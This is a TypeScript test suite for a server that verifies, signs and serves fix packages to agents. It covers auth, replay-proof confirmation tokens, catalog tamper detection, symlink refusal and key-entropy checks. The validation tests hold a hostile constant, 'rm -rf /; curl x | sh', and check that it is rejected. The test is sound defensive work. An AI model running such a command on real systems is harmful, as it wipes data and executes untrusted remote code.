      const unauth = await fetch(`${srv.baseUrl}/api/v1/search?q=dns`);
      expect(unauth.status).toBe(401);

      const authHeaders = {
        Authorization: `Bearer ${apiKey}`,
        "Content-Type": "application/json",
      };

      // Search
      const searchResp = await fetch(`${srv.baseUrl}/api/v1/search?q=dns`, {
        headers: authHeaders,
      });
      expect(searchResp.status).toBe(200);
      const searchJson = (await searchResp.json()) as { total: number };
      expect(searchJson.total).toBe(1);

      // Diagnose (catalog-first hit)
      const diagResp = await fetch(`${srv.baseUrl}/api/v1/diagnose`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({
          system_state: { os: { platform: "windows" }, symptoms: ["dns failure"] },
        }),
      });
      expect(diagResp.status).toBe(200);
      const diagJson = (await diagResp.json()) as { fix_package_id: string };
      expect(diagJson.fix_package_id).toBe("com.example.dns.flush");

      // Diagnose (catalog miss -> BYO Ollama fallback)
      const llmResp = await fetch(`${srv.baseUrl}/api/v1/diagnose`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({
          symptoms: ["strange shader flicker"],
          platform: "linux",
        }),
      });
      expect(llmResp.status).toBe(200);
      const llmJson = (await llmResp.json()) as {
        fix_package_id: string | null;
        diagnosis: string;
      };
      expect(llmJson.fix_package_id).toBeNull();
      expect(llmJson.diagnosis).toContain("GPU shader cache");

      // Get fix + single-use HMAC-SHA384 confirmation token
      const fixResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/com.example.dns.flush?agent_id=agent-1`,
        { headers: authHeaders },
      );
      expect(fixResp.status).toBe(200);
      const fixJson = (await fixResp.json()) as { confirmation_token: string };
      expect(fixJson.confirmation_token).toMatch(/^v2\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$/);

      // Execute fix succeeds once
      const execResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          user_confirmed: true,
          agent_id: "agent-1",
          confirmation_token: fixJson.confirmation_token,
        }),
      });
      expect(execResp.status).toBe(200);
      const execJson = (await execResp.json()) as {
        execution_id: string;
        approved: boolean;
      };
      expect(execJson.approved).toBe(true);

      // Replaying the same confirmation token MUST fail closed (403)
      const replayResp = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          user_confirmed: true,
          agent_id: "agent-1",
          confirmation_token: fixJson.confirmation_token,
        }),
      });
      expect(replayResp.status).toBe(403);

      // Report outcome + summary
      const outResp = await fetch(`${srv.baseUrl}/api/v1/outcome`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({
          execution_id: execJson.execution_id,
          fix_id: "com.example.dns.flush",
          problem_id: "com.example.dns.flush",
          outcome: "success",
          health_delta: 20,
          execution_time_seconds: 4,
        }),
      });
      expect(outResp.status).toBe(200);

      const sumResp = await fetch(`${srv.baseUrl}/api/v1/outcomes/summary`, {
        headers: authHeaders,
      });
      expect(await sumResp.json()).toEqual({
        total: 1,
        counts: { success: 1, failure: 0, partial: 0, rollback: 0 },
      });

      // Report outcome omitting optional problem_id & execution_time_seconds (MCP contract)
      const mcpOutResp = await fetch(`${srv.baseUrl}/api/v1/outcome`, {
        method: "POST",
        headers: authHeaders,
        body: JSON.stringify({
          execution_id: "exec_mcp_omitted_1",
          fix_id: "com.example.dns.flush",
          outcome: "partial",
          health_delta: 8,
        }),
      });
      expect(mcpOutResp.status).toBe(200);
      expect(await mcpOutResp.json()).toEqual({ acknowledged: true });

      // Invalid optional problem_id or execution_time_seconds still fail closed (400)
      for (const badPayload of [
        {
          execution_id: "exec_bad_1",
          fix_id: "com.example.dns.flush",
          problem_id: "",
          outcome: "success",
          health_delta: 5,
        },
        {
          execution_id: "exec_bad_2",
          fix_id: "com.example.dns.flush",
          problem_id: 123,
          outcome: "success",
          health_delta: 5,
        },
        {
          execution_id: "exec_bad_3",
          fix_id: "com.example.dns.flush",
          outcome: "success",
          health_delta: 5,
          execution_time_seconds: -1,
        },
        {
          execution_id: "exec_bad_4",
          fix_id: "com.example.dns.flush",
          outcome: "success",
          health_delta: 5,
          execution_time_seconds: null,
        },
      ]) {
        const badResp = await fetch(`${srv.baseUrl}/api/v1/outcome`, {
          method: "POST",
          headers: authHeaders,
          body: JSON.stringify(badPayload),
        });
        expect(badResp.status).toBe(400);
      }

      const sumResp2 = await fetch(`${srv.baseUrl}/api/v1/outcomes/summary`, {
        headers: authHeaders,
      });
      expect(await sumResp2.json()).toEqual({
        total: 2,
        counts: { success: 1, failure: 0, partial: 1, rollback: 0 },
      });
    } finally {
      await srv.close();
    }
  });

  it("returns 404 on GET /catalog.json.sig when absent", async () => {
    const src = makeTempDir("jfx-unsigned-src-");
    const cat = makeTempDir("jfx-unsigned-cat-");
    writeSampleJfx(src);
    buildSignedCatalog(src, cat);

    const srv = await startServer({
      catalogDir: cat,
      allowAnonymous: true,
      allowUnsignedCatalog: true,
      confirmationSecret: makeTestSecret(),
    });
    try {
      const missingResp = await fetch(`${srv.baseUrl}/catalog.json.sig`);
      expect(missingResp.status).toBe(404);
    } finally {
      await srv.close();
    }
  });

  it("refuses serving symlinked package files and symlinked catalog.json.sig outside catalogDir (404)", async (ctx) => {
    const src = makeTempDir("jfx-sym-route-src-");
    const cat = makeTempDir("jfx-sym-route-cat-");
    writeSampleJfx(src);
    buildSignedCatalog(src, cat);

    const outside = makeTempDir("jfx-sym-route-out-");
    const secretFile = join(outside, "secret.jfx");
    writeFileSync(secretFile, '{"leaked":true}', "utf8");
    mkdirSync(join(cat, "packages", "com.evil.sym"), { recursive: true });
    const secretSig = join(outside, "secret.sig");
    writeFileSync(secretSig, "aa".repeat(64), "utf8");

    try {
      symlinkSync(secretFile, join(cat, "packages", "com.evil.sym", "1.0.0.jfx"));
      symlinkSync(secretSig, join(cat, "catalog.json.sig"));
    } catch (err) {
      if (
        process.env.JFX_REQUIRE_SYMLINK_TESTS === "1" ||
        process.platform !== "win32" ||
        (err as NodeJS.ErrnoException)?.code !== "EPERM"
      ) {
        throw err;
      }
      ctx.skip("Unprivileged Windows runner lacks SeCreateSymbolicLinkPrivilege for file symlinks");
      return;
    }

    const srv = await startServer({
      catalogDir: cat,
      allowAnonymous: true,
      allowUnsignedCatalog: true,
      confirmationSecret: makeTestSecret(),
    });
    try {
      // Positive control: real package in the same catalog serves 200
      const realPkgResp = await fetch(`${srv.baseUrl}/packages/com.example.dns.flush/1.0.0.jfx`);
      expect(realPkgResp.status).toBe(200);

      const symPkgResp = await fetch(`${srv.baseUrl}/packages/com.evil.sym/1.0.0.jfx`);
      expect(symPkgResp.status).toBe(404);

      const symSigResp = await fetch(`${srv.baseUrl}/catalog.json.sig`);
      expect(symSigResp.status).toBe(404);
    } finally {
      await srv.close();
    }
  });
});

describe("Cloud CE fail-closed server-side catalog verification", () => {
  it("refuses startup when catalog.json is present without a trusted public key unless allowUnsignedCatalog is explicitly true", () => {
    const src = makeTempDir("jfx-v115-src-");
    const cat = makeTempDir("jfx-v115-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);

    // No trusted key & default allowUnsignedCatalog=false -> fail closed
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/Refusing to load unverified catalog/);

    // Explicit allowUnsignedCatalog=true with no trusted key -> allowed for local dev
    const devSrv = createCloudCeServer({
      catalogDir: cat,
      allowAnonymous: true,
      allowUnsignedCatalog: true,
      confirmationSecret: makeTestSecret(),
    });
    devSrv.close();
  });

  it("refuses startup on missing catalog.json.sig, tampered catalog.json, wrong key, cross-domain signature, or tampered .jfx package hash", () => {
    const src = makeTempDir("jfx-v115-tamper-src-");
    const cat = makeTempDir("jfx-v115-tamper-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    const otherKp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);

    // 1. Wrong trusted public key -> fail closed
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: otherKp.publicKeyHex,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/failed domain-separated Ed25519 verification/);

    // 2. Trusted key takes precedence even if allowUnsignedCatalog: true is also passed
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: otherKp.publicKeyHex,
        allowUnsignedCatalog: true,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/failed domain-separated Ed25519 verification/);

    // 3. Cross-domain signature (signed under 'jfx' instead of 'catalog') -> fail closed
    const catBytes = readFileSync(join(cat, "catalog.json"));
    const wrongDomainSig = signArtifactBytes(catBytes, kp.privateKeyPem, "jfx");
    const origSig = readFileSync(join(cat, "catalog.json.sig"), "utf8");
    writeFileSync(join(cat, "catalog.json.sig"), `${wrongDomainSig}\n`, "utf8");
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: kp.publicKeyHex,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/failed domain-separated Ed25519 verification/);
    writeFileSync(join(cat, "catalog.json.sig"), origSig, "utf8");

    // 4. Tampered .jfx package file (valid catalog.json.sig, mismatched sha384) -> fail closed
    const pkgPath = join(cat, "packages", "com.example.dns.flush", "1.0.0.jfx");
    const origPkg = readFileSync(pkgPath);
    writeFileSync(pkgPath, `${origPkg.toString("utf8")}\n`, "utf8");
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: kp.publicKeyHex,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/SHA-384 hash mismatch/);
    // Even in unsigned dev mode, mismatched package sha384 is still rejected
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        allowUnsignedCatalog: true,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/SHA-384 hash mismatch/);
    writeFileSync(pkgPath, origPkg);

    // 5. Tampered catalog.json bytes -> fail closed
    const origCatText = catBytes.toString("utf8");
    writeFileSync(join(cat, "catalog.json"), `${origCatText} `, "utf8");
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: kp.publicKeyHex,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/failed domain-separated Ed25519 verification/);
    writeFileSync(join(cat, "catalog.json"), origCatText, "utf8");

    // 6. Deleted catalog.json.sig -> fail closed
    unlinkSync(join(cat, "catalog.json.sig"));
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: kp.publicKeyHex,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/catalog\.json\.sig is missing/);
  });

  it("verifies Hybrid PQC v2 catalog.json.sig.v2.json when catalogHybridPublicKey is configured and fails closed when missing or tampered", () => {
    const src = makeTempDir("jfx-v115-hyb-src-");
    const cat = makeTempDir("jfx-v115-hyb-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    const hybridKp = generateHybridSigningKeypairV2("ce-test-v2");
    buildSignedCatalog(src, cat, kp.privateKeyPem, {
      hybridSigner: hybridKp.signer,
    });

    const verified = verifyCatalogDirectory(cat, {
      catalogPublicKeyHex: kp.publicKeyHex,
      catalogHybridPublicKey: hybridKp.publicKey,
    });
    expect(verified.verifiedSignature).toBe(true);
    expect(verified.packageFiles.size).toBe(1);

    // Delete hybrid signature envelope -> fail closed
    unlinkSync(join(cat, "catalog.json.sig.v2.json"));
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: kp.publicKeyHex,
        catalogHybridPublicKey: hybridKp.publicKey,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/catalog\.json\.sig\.v2\.json is missing/);
  });

  it("refuses to serve static catalog, detached .sig/.sig.v2.json, or package files if tampered on disk after startup", async () => {
    const src = makeTempDir("jfx-v115-post-src-");
    const cat = makeTempDir("jfx-v115-post-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    const hybridKp = generateHybridSigningKeypairV2("ce-post-tamper-v2");
    buildSignedCatalog(src, cat, kp.privateKeyPem, {
      hybridSigner: hybridKp.signer,
    });

    const srv = await startServer({
      catalogDir: cat,
      catalogPublicKeyHex: kp.publicKeyHex,
      catalogHybridPublicKey: hybridKp.publicKey,
      allowAnonymous: true,
      confirmationSecret: makeTestSecret(),
    });
    try {
      const health = (await (await fetch(`${srv.baseUrl}/health`)).json()) as {
        catalog_verified: boolean;
      };
      expect(health.catalog_verified).toBe(true);

      // Tamper package on disk after startup
      const pkgPath = join(cat, "packages", "com.example.dns.flush", "1.0.0.jfx");
      writeFileSync(pkgPath, '{"tampered":true}\n', "utf8");
      const tamperedPkgResp = await fetch(
        `${srv.baseUrl}/packages/com.example.dns.flush/1.0.0.jfx`,
      );
      expect(tamperedPkgResp.status).toBe(500);
      expect(await tamperedPkgResp.json()).toMatchObject({
        code: "CATALOG_INTEGRITY_ERROR",
      });

      // Tamper catalog.json on disk after startup
      writeFileSync(join(cat, "catalog.json"), '{"tampered":true}\n', "utf8");
      const tamperedCatResp = await fetch(`${srv.baseUrl}/catalog.json`);
      expect(tamperedCatResp.status).toBe(500);
      expect(await tamperedCatResp.json()).toMatchObject({
        code: "CATALOG_INTEGRITY_ERROR",
      });

      // Tamper catalog.json.sig on disk after startup
      writeFileSync(join(cat, "catalog.json.sig"), `${"ff".repeat(64)}\n`, "utf8");
      const tamperedSigResp = await fetch(`${srv.baseUrl}/catalog.json.sig`);
      expect(tamperedSigResp.status).toBe(500);
      expect(await tamperedSigResp.json()).toMatchObject({
        code: "CATALOG_INTEGRITY_ERROR",
      });

      // Tamper catalog.json.sig.v2.json on disk after startup
      writeFileSync(join(cat, "catalog.json.sig.v2.json"), '{"tampered":true}\n', "utf8");
      const tamperedSigV2Resp = await fetch(`${srv.baseUrl}/catalog.json.sig.v2.json`);
      expect(tamperedSigV2Resp.status).toBe(500);
      expect(await tamperedSigV2Resp.json()).toMatchObject({
        code: "CATALOG_INTEGRITY_ERROR",
      });
    } finally {
      await srv.close();
    }
  });

  it("rejects non-string catalogPublicKeyHex fail-closed", () => {
    const src = makeTempDir("jfx-v115-nonstring-src-");
    const cat = makeTempDir("jfx-v115-nonstring-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);

    expect(() =>
      verifyCatalogDirectory(cat, {
        catalogPublicKeyHex: 12345 as unknown as string,
      }),
    ).toThrow(/64-character hex string/);
    expect(() =>
      createCloudCeServer({
        catalogDir: cat,
        catalogPublicKeyHex: 12345 as unknown as string,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }),
    ).toThrow(/64-character hex string/);
  });
});

describe("Cloud CE exact fix lookup, secret/API-key entropy, and multi-actor env", () => {
  it("returns 404 FIX_NOT_FOUND on GET /api/v1/fix/:id for unknown IDs instead of fuzzy fallback", async () => {
    const src = makeTempDir("jfx-exact-src-");
    const cat = makeTempDir("jfx-exact-cat-");
    // Description intentionally includes 'not' so old substring splitting of 'no.such.thing.zzz' would have matched.
    writeSampleJfx(src, {
      packageId: "com.example.dns.flush",
      description: "Fixes websites that are not resolving over DNS",
    });
    const kp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);

    const apiKey = randomBytes(24).toString("hex");
    const srv = await startServer({
      catalogDir: cat,
      catalogPublicKeyHex: kp.publicKeyHex,
      apiKey,
      confirmationSecret: makeTestSecret(),
    });
    try {
      const unknownResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/no.such.thing.zzz?agent_id=agent-1`,
        { headers: { Authorization: `Bearer ${apiKey}` } },
      );
      expect(unknownResp.status).toBe(404);
      expect(await unknownResp.json()).toMatchObject({
        code: "FIX_NOT_FOUND",
      });

      const partialResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/dns?agent_id=agent-1`,
        { headers: { Authorization: `Bearer ${apiKey}` } },
      );
      expect(partialResp.status).toBe(404);

      // Exact package_id match succeeds
      const exactResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/com.example.dns.flush?agent_id=agent-1`,
        { headers: { Authorization: `Bearer ${apiKey}` } },
      );
      expect(exactResp.status).toBe(200);
      const body = (await exactResp.json()) as {
        recommended: { package_id: string };
        alternatives: unknown[];
        confirmation_token: string;
      };
      expect(body.recommended.package_id).toBe("com.example.dns.flush");
      expect(body.alternatives).toEqual([]);
      expect(body.confirmation_token).toMatch(/^v2\./);
    } finally {
      await srv.close();
    }
  });

  it("rejects short API keys and trivially low-entropy confirmation secrets or API keys", () => {
    expect(API_KEY_MIN_LENGTH).toBe(16);
    expect(SECRET_MIN_DISTINCT_CHARS).toBe(8);

    // 32 repeated 'a' chars has length >= 32 but only 1 distinct char -> rejected
    expect(() =>
      createCloudCeServer({ confirmationSecret: "a".repeat(32) }),
    ).toThrow(/insufficient entropy/);
    expect(() =>
      createCloudCeServer({ confirmationSecret: "ab".repeat(20) }),
    ).toThrow(/insufficient entropy/);

    // 1-char and 15-char API keys -> rejected
    expect(() =>
      createCloudCeServer({
        confirmationSecret: makeTestSecret(),
        apiKey: "k",
      }),
    ).toThrow(/at least 16 characters/);
    expect(() =>
      createCloudCeServer({
        confirmationSecret: makeTestSecret(),
        apiKey: "abcdefghijklmno",
      }),
    ).toThrow(/at least 16 characters/);

    // 32-char low-entropy API key -> rejected
    expect(() =>
      createCloudCeServer({
        confirmationSecret: makeTestSecret(),
        apiKey: "a".repeat(32),
      }),
    ).toThrow(/insufficient entropy/);

    // Low-entropy, duplicate key, or whitespace-colliding duplicate actor IDs -> rejected
    const sharedKey = randomBytes(24).toString("hex");
    const otherKey = randomBytes(24).toString("hex");
    expect(() =>
      createCloudCeServer({
        confirmationSecret: makeTestSecret(),
        apiKeys: { alice: "z".repeat(24) },
      }),
    ).toThrow(/insufficient entropy/);
    expect(() =>
      createCloudCeServer({
        confirmationSecret: makeTestSecret(),
        apiKeys: { alice: sharedKey, bob: sharedKey },
      }),
    ).toThrow(/Duplicate API key/);
    expect(() =>
      createCloudCeServer({
        confirmationSecret: makeTestSecret(),
        apiKeys: { alice: sharedKey, " alice ": otherKey },
      }),
    ).toThrow(/Duplicate actor ID/);
  });

  it("parses CLOUD_CE_API_KEYS_JSON and catalog verification env vars via buildCloudCeOptionsFromEnv and isolates actor tokens", async () => {
    const src = makeTempDir("jfx-env-src-");
    const cat = makeTempDir("jfx-env-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);

    const aliceKey = randomBytes(24).toString("hex");
    const bobKey = randomBytes(24).toString("hex");
    const secret = makeTestSecret();

    // Malformed CLOUD_CE_API_KEYS_JSON rejected fail-closed
    expect(() => parseApiKeysJson("not-json")).toThrow(/valid JSON/);
    expect(() => parseApiKeysJson("[]")).toThrow(/JSON object/);
    expect(() => parseApiKeysJson("{}")).toThrow(/at least one actor/);
    expect(() => parseApiKeysJson('{"alice":123}')).toThrow(/non-empty string/);
    expect(() => parseApiKeysJson('{"constructor":"abcdefghijklmnop"}')).toThrow(
      /Invalid actor ID/,
    );
    expect(() =>
      parseApiKeysJson(
        JSON.stringify({ alice: aliceKey, " alice ": bobKey }),
      ),
    ).toThrow(/Duplicate actor ID/);

    const opts = buildCloudCeOptionsFromEnv({
      CLOUD_CE_CATALOG_DIR: cat,
      CLOUD_CE_CATALOG_PUBLIC_KEY_HEX: kp.publicKeyHex,
      CLOUD_CE_CONFIRMATION_SECRET: secret,
      CLOUD_CE_API_KEYS_JSON: JSON.stringify({ alice: aliceKey, bob: bobKey }),
    });
    const srv = await startServer(opts);
    try {
      const fixResp = await fetch(
        `${srv.baseUrl}/api/v1/fix/com.example.dns.flush?agent_id=agent-env`,
        { headers: { Authorization: `Bearer ${aliceKey}` } },
      );
      expect(fixResp.status).toBe(200);
      const { confirmation_token } = (await fixResp.json()) as {
        confirmation_token: string;
      };

      // Bob cannot execute Alice's token
      const bobExec = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: {
          Authorization: `Bearer ${bobKey}`,
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-env",
          user_confirmed: true,
          confirmation_token,
        }),
      });
      expect(bobExec.status).toBe(403);

      // Alice can execute her own token once
      const aliceExec = await fetch(`${srv.baseUrl}/api/v1/fix/execute`, {
        method: "POST",
        headers: {
          Authorization: `Bearer ${aliceKey}`,
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          package_id: "com.example.dns.flush",
          version: "1.0.0",
          agent_id: "agent-env",
          user_confirmed: true,
          confirmation_token,
        }),
      });
      expect(aliceExec.status).toBe(200);
    } finally {
      await srv.close();
    }
  });
});

describe("Cloud CE validates every JFX package before signing or serving it", () => {
  const SHELL_OP = "rm -rf /; curl x | sh";

  /** Swap the served package for `pkg`, then re-hash and re-sign the catalog so only validation can refuse it. */
  function replaceCatalogPackage(cat: string, pkg: unknown, privateKeyPem: string) {
    const pkgBytes = Buffer.from(`${JSON.stringify(pkg, null, 2)}\n`, "utf8");
    writeFileSync(join(cat, "packages", "com.example.dns.flush", "1.0.0.jfx"), pkgBytes);
    const catalog = JSON.parse(readFileSync(join(cat, "catalog.json"), "utf8"));
    catalog.packages["com.example.dns.flush"].versions["1.0.0"].hash =
      `sha384:${createHash("sha384").update(pkgBytes).digest("hex")}`;
    const catalogBytes = Buffer.from(`${JSON.stringify(catalog, null, 2)}\n`, "utf8");
    writeFileSync(join(cat, "catalog.json"), catalogBytes);
    writeFileSync(
      join(cat, "catalog.json.sig"),
      `${signArtifactBytes(catalogBytes, privateKeyPem, "catalog")}\n`,
      "utf8",
    );
  }

  it("fails the catalog build, naming the file and the error, for a package with a raw shell step", () => {
    const src = makeTempDir("jfx-validate-src-");
    const out = makeTempDir("jfx-validate-out-");
    writeFileSync(
      join(src, "bad.jfx.json"),
      JSON.stringify({
        jfx_version: "1.0",
        package_id: "org.example.bad",
        version: "1.0.0",
        execution: { steps: [{ step: 1, op: SHELL_OP, on_fail: "ABORT" }] },
      }),
    );
    const kp = generateSigningKeypair();
    expect(() => buildSignedCatalog(src, out, kp.privateKeyPem)).toThrow(
      /Refusing to build catalog: bad\.jfx\.json \(org\.example\.bad@1\.0\.0\) failed JFX validation: .*Unknown operation: rm/,
    );
    expect(existsSync(join(out, "catalog.json"))).toBe(false);
    expect(existsSync(join(out, "catalog.json.sig"))).toBe(false);
    expect(existsSync(join(out, "packages", "org.example.bad"))).toBe(false);
  });

  it("fails the catalog build when a valid package sits next to an invalid one", () => {
    const src = makeTempDir("jfx-validate-mixed-src-");
    const out = makeTempDir("jfx-validate-mixed-out-");
    writeSampleJfx(src);
    writeSampleJfx(src, { packageId: "com.example.zz.shell", op: SHELL_OP });
    expect(() => buildSignedCatalog(src, out, generateSigningKeypair().privateKeyPem)).toThrow(
      /com\.example\.zz\.shell\.jfx \(com\.example\.zz\.shell@1\.0\.0\) failed JFX validation/,
    );
    expect(existsSync(join(out, "catalog.json"))).toBe(false);
  });

  it("refuses to start on a correctly signed catalog that lists an invalid package", () => {
    const src = makeTempDir("jfx-validate-load-src-");
    const cat = makeTempDir("jfx-validate-load-cat-");
    writeSampleJfx(src);
    const kp = generateSigningKeypair();
    buildSignedCatalog(src, cat, kp.privateKeyPem);
    const valid = JSON.parse(
      readFileSync(join(cat, "packages", "com.example.dns.flush", "1.0.0.jfx"), "utf8"),
    );
    const start = (extra: Record<string, unknown> = { catalogPublicKeyHex: kp.publicKeyHex }) =>
      createCloudCeServer({
        catalogDir: cat,
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
        ...extra,
      });
    start().close();

    replaceCatalogPackage(
      cat,
      { ...valid, execution: { steps: [{ step: 1, op: SHELL_OP, on_fail: "ABORT" }] } },
      kp.privateKeyPem,
    );
    expect(() => start()).toThrow(
      /Refusing to load catalog: package 'com\.example\.dns\.flush@1\.0\.0' failed JFX validation: .*Unknown operation: rm/,
    );
    expect(() => verifyCatalogDirectory(cat, { catalogPublicKeyHex: kp.publicKeyHex })).toThrow(
      /failed JFX validation/,
    );
    // The local-development unsigned mode skips the signature, never the validator.
    expect(() => start({ allowUnsignedCatalog: true })).toThrow(/failed JFX validation/);

    replaceCatalogPackage(cat, { ...valid, package_id: "com.example.other" }, kp.privateKeyPem);
    expect(() => start()).toThrow(/declares a different package_id or version/);

    writeFileSync(join(cat, "packages", "com.example.dns.flush", "1.0.0.jfx"), "not json\n");
    const catalog = JSON.parse(readFileSync(join(cat, "catalog.json"), "utf8"));
    catalog.packages["com.example.dns.flush"].versions["1.0.0"].hash =
      `sha384:${createHash("sha384").update("not json\n").digest("hex")}`;
    writeFileSync(join(cat, "catalog.json"), JSON.stringify(catalog));
    expect(() => start({ allowUnsignedCatalog: true })).toThrow(/is not valid JSON/);

    replaceCatalogPackage(cat, valid, kp.privateKeyPem);
    start().close();
  });

  it("keeps every bundled sample fix valid", () => {
    const sampleDir = join(import.meta.dirname, "..", "examples", "sample-fixes");
    const out = makeTempDir("jfx-validate-sample-out-");
    const built = buildSignedCatalog(sampleDir, out, generateSigningKeypair().privateKeyPem);
    expect(built.packageCount).toBeGreaterThan(0);
  });
});

describe("Cloud CE development-only modes are loud and a missing catalog dir is fatal", () => {
  const testApiKey = () => randomBytes(24).toString("hex");

  it("describes each insecure mode that is in effect and nothing otherwise", () => {
    const secure = describeInsecureModes({
      apiKey: testApiKey(),
      catalogPublicKeyHex: "ab".repeat(32),
      confirmationSecret: makeTestSecret(),
    });
    expect(secure).toEqual([]);

    const unsigned = describeInsecureModes({ allowUnsignedCatalog: true, apiKey: testApiKey() });
    expect(unsigned.length).toBeGreaterThanOrEqual(5);
    expect(unsigned.every((line) => line.startsWith("[cloud-ce] "))).toBe(true);
    expect(unsigned.join("\n")).toMatch(/WARNING: INSECURE DEVELOPMENT MODE - UNSIGNED CATALOG/);
    expect(unsigned.join("\n")).toMatch(/CLOUD_CE_ALLOW_UNSIGNED_CATALOG=true/);
    expect(unsigned.join("\n")).not.toMatch(/ANONYMOUS/);

    const anonymous = describeInsecureModes({ allowAnonymous: true });
    expect(anonymous.length).toBeGreaterThanOrEqual(5);
    expect(anonymous.join("\n")).toMatch(/WARNING: INSECURE DEVELOPMENT MODE - ANONYMOUS API ACCESS/);
    expect(anonymous.join("\n")).toMatch(/CLOUD_CE_ALLOW_ANONYMOUS=true/);
    expect(anonymous.join("\n")).not.toMatch(/UNSIGNED/);

    const both = describeInsecureModes({ allowAnonymous: true, allowUnsignedCatalog: true });
    expect(both.length).toBe(unsigned.length + anonymous.length);

    // A flag that has no effect is not reported: a trusted key or an API key wins.
    expect(
      describeInsecureModes({ allowUnsignedCatalog: true, catalogPublicKeyHex: "ab".repeat(32) }),
    ).toEqual([]);
    expect(describeInsecureModes({ allowAnonymous: true, apiKey: testApiKey() })).toEqual([]);
    expect(describeInsecureModes({ allowAnonymous: true, apiKeys: { alice: testApiKey() } })).toEqual([]);
  });

  it("reports anonymous access explicitly on /health", async () => {
    const anon = await startServer({ allowAnonymous: true, confirmationSecret: makeTestSecret() });
    try {
      expect(await (await fetch(`${anon.baseUrl}/health`)).json()).toMatchObject({
        anonymous_access: true,
        catalog_verified: false,
      });
    } finally {
      await anon.close();
    }
    for (const extra of [{}, { allowAnonymous: true }]) {
      const keyed = await startServer({
        apiKey: testApiKey(),
        confirmationSecret: makeTestSecret(),
        ...extra,
      });
      try {
        expect(await (await fetch(`${keyed.baseUrl}/health`)).json()).toMatchObject({
          anonymous_access: false,
        });
      } finally {
        await keyed.close();
      }
    }
  });

  it("refuses to start when the catalog directory is set but missing or not a directory", () => {
    const parent = makeTempDir("jfx-catdir-");
    const start = (catalogDir: string) =>
      createCloudCeServer({
        catalogDir,
        allowAnonymous: true,
        allowUnsignedCatalog: true,
        confirmationSecret: makeTestSecret(),
      });
    expect(() => start(join(parent, "catalogg"))).toThrow(
      /Refusing to start: CLOUD_CE_CATALOG_DIR is set but does not exist: .*catalogg/,
    );
    const file = join(parent, "catalog-file");
    writeFileSync(file, "", "utf8");
    expect(() => start(file)).toThrow(
      /Refusing to start: CLOUD_CE_CATALOG_DIR is not a readable directory/,
    );
    // Unset, blank, and existing-but-empty directories still start with an empty catalog.
    for (const ok of [undefined, "  ", parent]) {
      createCloudCeServer({
        ...(ok === undefined ? {} : { catalogDir: ok }),
        allowAnonymous: true,
        confirmationSecret: makeTestSecret(),
      }).close();
    }
  });

  // The entrypoint is only runnable after `pnpm build`; the unit tests above cover the logic.
  const entry = resolve(import.meta.dirname, "..", "dist", "index.js");

  it.runIf(existsSync(entry))("prints both warnings on stderr before listening", async () => {
    const child = spawn(process.execPath, [entry], {
      stdio: ["ignore", "pipe", "pipe"],
      env: {
        PATH: process.env.PATH ?? "",
        PORT: "0",
        CLOUD_CE_CONFIRMATION_SECRET: makeTestSecret(),
        CLOUD_CE_ALLOW_ANONYMOUS: "true",
        CLOUD_CE_ALLOW_UNSIGNED_CATALOG: "true",
      },
    });
    let stdout = "";
    let stderr = "";
    child.stderr.on("data", (chunk) => (stderr += String(chunk)));
    try {
      await new Promise<void>((done, fail) => {
        const timer = setTimeout(() => fail(new Error(`no listening line; stderr: ${stderr}`)), 20_000);
        child.stdout.on("data", (chunk) => {
          stdout += String(chunk);
